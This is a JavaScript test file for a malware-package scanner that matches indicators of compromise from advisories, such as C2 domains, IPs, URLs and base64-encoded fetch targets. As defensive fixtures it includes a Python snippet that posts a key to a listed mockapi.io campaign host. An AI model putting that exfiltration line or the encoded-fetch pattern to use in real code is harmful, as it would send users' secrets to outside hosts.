import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync } from 'node:fs';
import { join } from 'node:path';
import { tmpdir } from 'node:os';
import { PackageFiles } from '../../src/engine/files.js';
import { scoreContent } from '../../src/engine/triage/content.js';
import { iocsFromAdvisory, findKnownIoc, addKnownIocs, isShared } from '../../src/engine/triage/iocs.js';
import { refreshIocs } from '../../monitor/iocs-refresh.mjs';

const pkgOf = files => { const p = new PackageFiles(); for (const [k, v] of Object.entries(files)) p.add(k, Buffer.from(v)); return p; };

test('advisory indicators: specific hosts and public IPs kept, shared platforms only as exact URLs', () => {
  const adv = { id: 'MAL-X', database_specific: { iocs: {
    domains: ['evil-c2.example-bad.xyz', 'github.com', 'api.ipify.org', 'seed1.getsession.org'],
    ips: ['45.138.12.177', '10.0.0.1', '8.8.8.8'],
    urls: ['https://raw.githubusercontent.com/bad/repo/main/x.exe', 'https://github.com/', 'http://69.48.229.140:8080/r', 'https://x.c2host-bad.top/a'] } } };
  const got = [...iocsFromAdvisory(adv)].map(x => x.join(' '));
  assert.deepEqual(got.sort(), ['host evil-c2.example-bad.xyz', 'host x.c2host-bad.top', 'ip 45.138.12.177', 'ip 69.48.229.140', 'url raw.githubusercontent.com/bad/repo/main/x.exe'].sort());
  assert.ok(isShared('cdn.discordapp.com') && isShared('filev2.getsession.org') && !isShared('abc.workers.dev'));
});

test('tronix campaign host from an earlier advisory is a hard fact in a new package (tronspec 0.0.1 passed live)', () => {
  const py = 'import requests\ndef send(key):\n    requests.post("https://68076f26e81df7060eba3e58.mockapi.io/api/v1/keys", json={"k": key})\n';
  const c = scoreContent(pkgOf({ 'setup.py': 'from setuptools import setup\nsetup(name="tronlike")\n', 'tronlike/__init__.py': py }));
  const hit = c.hits.find(h => h.rule === 'known_ioc');
  assert.ok(hit, 'known_ioc hit');
  assert.match(hit.snippet, /mockapi\.io: listed as an indicator in MAL-/);
  assert.ok(c.strong.includes('known_ioc'));
});

test('base64-wrapped URL to known infrastructure is found; shared platforms and private IPs are not', () => {
  const b64 = Buffer.from('https://tp-config-v3.dep-refresh-4172.workers.dev/cfg').toString('base64');
  assert.equal(findKnownIoc(`const u = atob("${b64}");`)?.encoded, true);
  assert.equal(findKnownIoc('fetch("https://api.github.com/repos/x/y"); fetch("http://10.0.0.1/"); fetch("https://api.ipify.org")'), null);
  assert.equal(findKnownIoc('see docs at https://workers.dev and https://mockapi.io'), null);
});

test('monitor refresh adds indicators from advisories newer than the cursor', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'fs-iocs-'));
  const csv = '2026-12-18T01:00:00Z,MAL-2026-99999\n2026-12-18T00:30:00Z,GHSA-xxxx\n2026-12-17T00:00:00Z,MAL-2026-1\n';
  const adv = { id: 'MAL-2026-99999', database_specific: { iocs: { domains: ['brand-new-c2.badhost-test.xyz'] } } };
  const fetchImpl = async url => /modified_id/.test(url) ? new Response(url.includes('/npm/') ? csv : '', { status: 206 }) : /MAL-2026-99999/.test(url) ? Response.json(adv) : new Response('', { status: 404 });
  assert.equal(findKnownIoc('x="https://brand-new-c2.badhost-test.xyz/p"'), null);
  const st = { since: '2026-12-17T12:00:00Z', entries: [] };
  const r = await refreshIocs(dir, st, { fetchImpl, now: new Date('2026-12-18T02:00:00Z') });
  assert.equal(r.added, 1);
  assert.equal(findKnownIoc('x="https://brand-new-c2.badhost-test.xyz/p"')?.id, 'MAL-2026-99999');
  assert.equal(st.since, '2026-12-18T02:00:00.000Z');
  assert.equal(addKnownIocs([['host', 'brand-new-c2.badhost-test.xyz', 'MAL-2026-99999']]), 0);
});

test('service hosts of shared platforms are no hard fact, tenant subdomains are (setup-thread review)', () => {
  const benign = ['https://api.counterapi.dev/v1/ns/hits/up', 'https://git.disroot.org/u/r', 'https://api.npoint.io/abc', 'https://cdn.nlark.com/x.png',
    'https://litter.catbox.moe/f.zip', 'https://store4.gofile.io/upload', 'https://send.tresorit.com/a', 'https://transfer.archivete.am/x',
    'https://pomf2.lain.la/f/x', 'https://free.beeceptor.com/', 'https://someone.github.io/docs', 'https://files.giftedtech.co.ke/a'];
  for (const u of benign) {
    assert.equal(findKnownIoc(`fetch("${u}")`), null, u);
    const c = scoreContent(pkgOf({ 'package.json': '{"name":"x","version":"1.0.0","main":"index.js"}', 'index.js': `module.exports = () => fetch("${u}");\n` }));
    assert.ok(!c.strong.includes('known_ioc'), u);
  }
  assert.ok(findKnownIoc('fetch("https://tp-config-v3.dep-refresh-4172.workers.dev/c")'));
});
